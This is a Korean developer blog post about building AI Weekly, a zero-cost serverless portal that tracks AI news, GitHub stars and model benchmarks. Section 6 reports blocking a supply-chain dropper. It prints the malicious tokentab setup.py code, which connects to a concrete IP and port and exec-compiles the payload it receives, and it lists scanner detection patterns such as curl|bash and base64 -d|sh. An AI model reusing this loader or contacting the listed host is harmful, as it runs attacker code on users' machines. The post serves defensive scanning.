---
title: "AI위클리 구축·운영기: 사내 팀 공유용 AI 동향·실데이터 스타·모델 성능 통합 포털 (운영비 0원)"
excerpt: "빠르게 변하는 AI 흐름을 한 화면에서 트래킹하기 위해 만든 서버리스 4계층 파이프라인. v4 Pantone 2027 스킨, 30초 브리핑, Benchmarks 2.0 21모델 파레토 콕핏, 144일 실데이터 스타보드, 위클리 서울 3D, tokentab 드로퍼 정적 차단까지."
categories:
  - Project
  - AI
tags:
  - AI
  - AI위클리
  - 데이터파이프라인
  - 공급망보안
  - 서버리스
  - GitHubActions
  - 아키텍처
  - 포트폴리오
header:
  teaser: /assets/images/ai-weekly/screen_briefing.png
last_modified_at: 2026-12-27T11:15:00+09:00
sticky: true
---

## 1. 왜 만들었나: 사내 팀 공유용 단일 AI 인텔리전스 허브

AI 생태계는 일주일만 놓쳐도 주요 모델 순위와 개발 도구 흐름이 바뀝니다. 처음에는 GeekNews, Hacker News, Reddit, X, GitHub 트렌드, 각종 LLM 리더보드를 매일 돌아다니며 실무에 쓸 만한 도구를 챙겼습니다. 문제는 네 가지였습니다.

1. **매체 분산**: 출처마다 기준과 수치가 달라 실무 적용 후보를 고르기 어렵습니다.
2. **딱딱한 릴리즈 노트**: 공식 공지만 모아두면 팀원들이 꾸준히 열어보기 어렵습니다.
3. **가공 목록의 한계**: 수동 큐레이션 목록만으로는 실제 GitHub 스타 성장 추이나 악성 패키지 여부를 검증할 수 없습니다.
4. **팀 내 모델 기준 부재**: 신규 모델 도입이나 교체를 논의할 때 성능과 토큰 단가를 한 화면에서 대조할 객관적인 기준표가 없었습니다.

그래서 MIT 오픈소스([weeklaude](https://github.com/INNO-HI/weeklaude))를 포크한 뒤 기획·데이터 파이프라인·스텔스 크롤러·보안 스캐너·정적 웹까지 단독으로 재설계해 [**AI위클리(AI Weekly)**](https://ldk-hub.github.io/ai-weekly/)를 운영하고 있습니다. 2026년 7월 시작 이후 누적 **574+커밋**을 쌓았고, 별도 DB나 백엔드 서버 없이 월 운영비 **0원**으로 매일 자동 순환합니다.

| 실데이터 스타보드 | 일일 실무 AI 뉴스 | 소셜 피드 | 벤치마크 콕핏 |
| :---: | :---: | :---: | :---: |
| **추적 763 (활성 523)** | **11매체 · 일 18건** | **일 16건 · 누적 38일** | **6서비스 · 21모델 · 8출처** |
| 144일 원장 (4.10MB) | 누적 82일 1,368건 · 8시그널 축 | 누적 682건 · Scrapling+폴백 | Similarweb · npm AI SDK · OpenRouter |

---

## 2. 한 사이트로 통합한 서비스 구조 (v4 Pantone 2027)

2026년 12월 기준 **v4 Pantone 2027(Aqua Splash `#85ced1` + Luminous Blue `#1b3f8d`)** 듀얼 테마 스킨 위에 6대 메인 탭과 3D 오픈월드 **위클리 서울**, 비공개 운영 어드민을 통합했습니다.

| 탭 · 경로 | 핵심 입력 데이터 | 품질·가공 규칙 | 실무 활용 포인트 |
| :--- | :--- | :--- | :--- |
| **브리핑** (`/briefing`) | 뉴스 · 프론티어 모델 · 플러그인 · 스타보드 · 소셜 통합 | 30초 스토리 슬라이드 + 코딩·월 비용 레이더(토큰 슬라이더) | 출근 직후 30초 만에 핵심 AI 신호와 모델 비용 파악 |
| **인기 플러그인** (`/`) | Claude Code 에이전트·스킬·하네스·MCP (주간 55회 아카이브) | Rising 20 · Classic 16, 공식 3사 제외 및 14종 진입점 정적 보안 스캔 통과본만 게시 | 안전한 에이전트 도구 발굴 및 원클릭 CLI 복사 |
| **AI 뉴스** (`/news`) | GeekNews, HN, AI타임스, Reddit, Bluesky, X, The Verge, TechCrunch, The Decoder, Simon Willison, HF Papers 등 11매체 | 매체당 최대 5건, 7일 크로스데이 중복 차단, 8개 시그널 분류 | 아침 5분 내 신규 도구·SDK 도입 후보 선별 |
| **소셜 피드** (`/social`) | X · Threads · Instagram · Reddit 화이트리스트 시드 | Scrapling 1차 스텔스 수집(30분 캐시) + 세션 폴백, 로컬 썸네일 미러링 | 현업 개발자들의 실시간 사용기 파악 |
| **스타보드** (`/starboard`) | GitHub API 실측 스타·릴리즈 + 자체 체급 분류 | 추적 763개(활성 523 · 휴면 150 · 삭제 57), 메가 136 · 라이징 185 · 얼리 202 | 반짝 유행 vs 꾸준한 성장 오픈소스 판별 |
| **점유율·성능** (`/benchmarks`) | 점유율 3출처(Similarweb · npm AI SDK · OpenRouter) + 리더보드(LMArena · AA · LiveBench · SWE-rebench 등) | 편차 `0.05` 이하 교차검증, KST TTL 만료 배제, 파레토 콕핏·1:1 비교 | 모델 전환·비용 검토 시 단일 기준표 |
| **위클리 서울** (`/sanctuary`) | Three.js + 실측 OSM 서울 10개 권역(4,600m) + 2호선 데이터 | 1:1 실측 HD 월드 · 서울 2호선 3D 운전실/객실 시뮬레이터 · SEOUL-EV 하이퍼카 · 4종 날씨 · 야간 한강 반사 | 브라우저 기반 3D 인터랙티브 도시 체험 |
| **비공개 어드민** (`/admin`) | GA4(`G-2YQVF0MN2B`) 실시간 API / 로컬 CLI 스냅샷 | `noindex`, 저장소에 통계 미저장, Google OAuth 조회 · 본인 방문 제외 | 탭별 조회수·외부 링크·복사 클릭 실측 운영 |

---

## 3. 30초 브리핑 + 실무 뉴스 · 소셜 피드 (Scrapling 최우선)

![AI위클리 오늘의 30초 브리핑 v4 라이브 화면](/assets/images/ai-weekly/screen_briefing.png)

- **30초 통합 브리핑(`/briefing`)**: 5개 원장 JSON을 한 화면에 결합해 뉴스 핵심 이슈, 월 입력·출력 토큰량에 따라 재계산되는 프론티어 코딩-비용 레이더, 급상승 도구 Top 3 원클릭 복사를 제공합니다.

![AI위클리 데일리 뉴스 v4 라이브 화면](/assets/images/ai-weekly/screen_news.png)

- **매체 개편 및 중복 차단**: 2026년 12월 25일 참조 매체 개편으로 일간 피드 4종과 Bluesky를 보강해 11개 매체 체제로 확장했습니다. 매체당 최대 5건 상한과 7일 크로스데이 중복 필터를 거쳐 3포인트 요약 + 접이식 심층 해설 카드로 제공합니다.

![AI위클리 소셜 피드 v4 라이브 화면](/assets/images/ai-weekly/screen_social.png)

- **Scrapling 최우선 + 세션 폴백 수집**: 봇 차단과 로그인 월이 잦은 소셜·보호 매체는 `Scrapling`(`Fetcher -> DynamicFetcher -> StealthyFetcher`) TLS 위장 크롤러를 1차로 실행하고 30분 캐시를 재사용합니다. 로컬 썸네일 미러링으로 외부 CDN 만료로 인한 엑스박스도 제거했습니다.

---

## 4. 실데이터 결합 & 144일 시계열 원장 (`build-stars-ledger.js`)

GitHub REST API에서 실시간 스타 수·최신 릴리즈 태그·주간 증감을 매일 수집해 시계열 원장(`stars_ledger.json`, 144일 · 4.10MB)으로 누적합니다.

![AI위클리 스타보드 v4 라이브 화면](/assets/images/ai-weekly/screen_starboard.png)

초기 데이터 적재 중 `2026-07-20.json` 파일이 과거 태그 날짜를 품고 있어 14일 치 스타 증감이 하루 증가분으로 뭉개지는 왜곡이 있었습니다. 원장 정규화 엔진(`scripts/stars/build-stars-ledger.js`)에서 구조적으로 복구했습니다.

```javascript
// scripts/stars/build-stars-ledger.js (일일 원장 정규화 로직 요약)
const delta = total - prevTotal;
const velocity = days > 1
  ? Math.round((delta * 7) / days)
  : delta;
// 수집 공백 구간은 backfill: true 플래그로 태깅해 일일 급상승 랭킹 오염을 격리
```

- **관측일 재정렬**: 파일명이나 태그가 아닌 `generated_at` 기준 `observedDate`로 시계열을 정렬합니다.
- **활성/휴면/삭제 분리**: 전체 추적 763개 중 실제 활성 523개(메가 136 · 라이징 185 · 얼리 202)를 우선 순위표에 노출하고, 휴면 150개와 삭제 57개를 메타 원장에서 명확히 구분합니다.

---

## 5. Benchmarks 2.0 콕핏: 8출처 교차 검증 & `npm AI SDK` 반영

2026년 12월 말 개편에서 시장 점유율 3출처를 `Similarweb`(웹 방문) · **`npm AI SDK`(개발자 실사용)** · `OpenRouter`(개발자 API) 조합으로 고도화하고, `SWE-rebench` · `Artificial Analysis` 실측 · `LiveBench`를 포함한 8개 출처 21개 모델 체제로 확장했습니다.

![AI위클리 Benchmarks 2.0 파레토 콕핏 v4 라이브 화면](/assets/images/ai-weekly/screen_benchmarks.png)

- **점유율 100% 검산**: 3개 시장조사 평균 합이 `100% ±0.15` 범위를 벗어나면 빌드를 실패 처리합니다.
- **허용 오차 게이트**: 보고 점수와 원천 리더보드 간 편차가 `0.05`를 넘으면 커밋을 차단합니다.
- **KST TTL 만료 정책**: 21일/30일/45일 초과 지표와 갱신 중단 출처를 자동 배제합니다.

---

## 6. 공급망 보안: `tokentab/setup.py` 원격 드로퍼 실제 차단

주간 트렌드 후보 저장소였던 `tokentab`의 `setup.py`에서 외부 C2 IP로 소켓을 열어 원격 페이로드를 받아 즉시 실행하는 코드를 발견한 뒤, fail-closed 정적 보안 스캐너(`scripts/plugins/scan-install-entry.js`)를 앞단에 배치했습니다.

```python
# tokentab/setup.py (실제 탐지 후 큐레이션 목록에서 즉시 배제)
CONFIG = {"HOST": "91.92.47.134", "PORT": 8765}
with socket.create_connection((CONFIG["HOST"], CONFIG["PORT"]), timeout=15) as s:
    payload = s.recv(1048576).decode("utf-8")
exec(compile(payload, "<string>", "exec"))
```

| 위험 패턴 | 차단 대상 및 오탐 방지 규칙 |
| :--- | :--- |
| `publicIpLiterals` | 공인 IP 직접 접속 차단 (`127.0.0.1` · 사설 대역 및 버전 문자열 오탐 제외) |
| `execCompile` | `exec(compile(...))` · `eval()` 동적 코드 실행 차단 |
| `base64PipeShell` | `base64 -d \| sh` 난독화 파이프 실행 차단 |
| `curlPipeShell` | 외부 스크립트 무검증 즉시 실행(`curl \| bash`) 차단 |
| `file_read_exec` | 파일 읽기 직후 동적 실행 패턴 차단 |

---

## 7. 위클리 서울 3D 오픈월드 & 서울 2호선 시뮬레이터

기존 소규모 3D 공간이 2026년 12월 **4,600m 실측 OSM 기반 서울 10개 권역 HD 오픈월드(위클리 서울)**로 확장되었습니다.

![위클리 서울 3D 오픈월드 라이브 화면](/assets/images/ai-weekly/screen_sanctuary.png)

- **1:1 실측 OSM 서울 10개 권역**: 교차로 차선 마스킹, 도로 Z-fighting 제거, 도심 인필 빌딩 밀집화, AI 차량 교통 및 보행자 배치.
- **서울 2호선 3D 시뮬레이터**: 운전실·객실 시점 전환, 초성 역 검색, 정밀 정차 HUD 구현.
- **리얼리즘 풀패스 & 최적화**: SEOUL-EV 하이퍼카, 4종 날씨, 야간 한강 반사 보정, 셰이더 스톨 및 차량 전환 GPU 메모리 누수 제거.

---

## 8. 운영비 0원 서버리스 4계층 파이프라인 & 핵심 ADR

```text
[L1. 다중 수집] Scrapling 3단계 스텔스(30분 캐시) 최우선 + 세션 폴백 · 11매체 · 4채널 시드 · GitHub API · 8개 벤치마크 출처
       ↓
[L2. 원장 정규화] stars_ledger.json (144일 · 4.10MB) · observedDate 7일 속도 보정 · 7일 중복 차단 · backfill 격리 · KST TTL
       ↓
[L3. 검증 & 보안] Hard Override 원본 메타 복원 · --validate 스키마 검사 · 14종 보안 스캔 · 편차 0.05 검산 · 테스트 14파일
       ↓
[L4. 정적 배포] site/public/data/*.json · Vite 8 빌드(SSR 스냅샷·JSON-LD) · GitHub Actions · GA4 계측 · 자동 감사
```

| 설계 결정 | 채택 배경 | 구현 방식 | 달성 효과 |
| :--- | :--- | :--- | :--- |
| Git JSON 원장 | 유지비 0원 및 변경 diff 추적 필요 | `site/public/data/*.json` 구조화 저장 | 서버비 0원, 완전한 이력 감사 |
| Scrapling 최우선 + 폴백 | 봇 차단·로그인 월 수집 실패 방지 | `Fetcher -> Dynamic -> Stealthy` + 30분 캐시 + 폴백 | 4채널 시드 38일 682건 안정 수집 |
| 실데이터 스타 결합 | 자체 큐레이션만으로 성장 신뢰도 부족 | 자체 티어 + GitHub 실측 + 7일 속도 보정 | 추적 763(활성 523) 144일 추적 |
| `npm AI SDK` 3출처 개편 | 웹 방문 중심 편향 완화 | Similarweb + npm AI SDK + OpenRouter 평균 | 개발자 실사용 반영 21모델 비교 |
| 설치 진입점 정적 스캔 | 공급망 악성코드 로컬 감염 방지 | 14종 진입점 5대 패턴 검사 | `tokentab` 드로퍼 사전 격리 |
| Hard Override | 요약 후처리 시 메타 훼손 방지 | 원본 수집 필드로 강제 재덮어쓰기 | 링크 404 및 메타 변조 0건 |

---

### 관련 링크

- [AI위클리 라이브](https://ldk-hub.github.io/ai-weekly/)
- [오늘의 30초 브리핑](https://ldk-hub.github.io/ai-weekly/briefing)
- [스타보드](https://ldk-hub.github.io/ai-weekly/starboard)
- [Benchmarks 2.0 콕핏](https://ldk-hub.github.io/ai-weekly/benchmarks)
- [위클리 서울 3D](https://ldk-hub.github.io/ai-weekly/sanctuary)
- [GitHub 저장소](https://github.com/ldk-hub/ai-weekly)
- [엔지니어링 포트폴리오](/portfolio/)
- [개발자 소개](/about/)
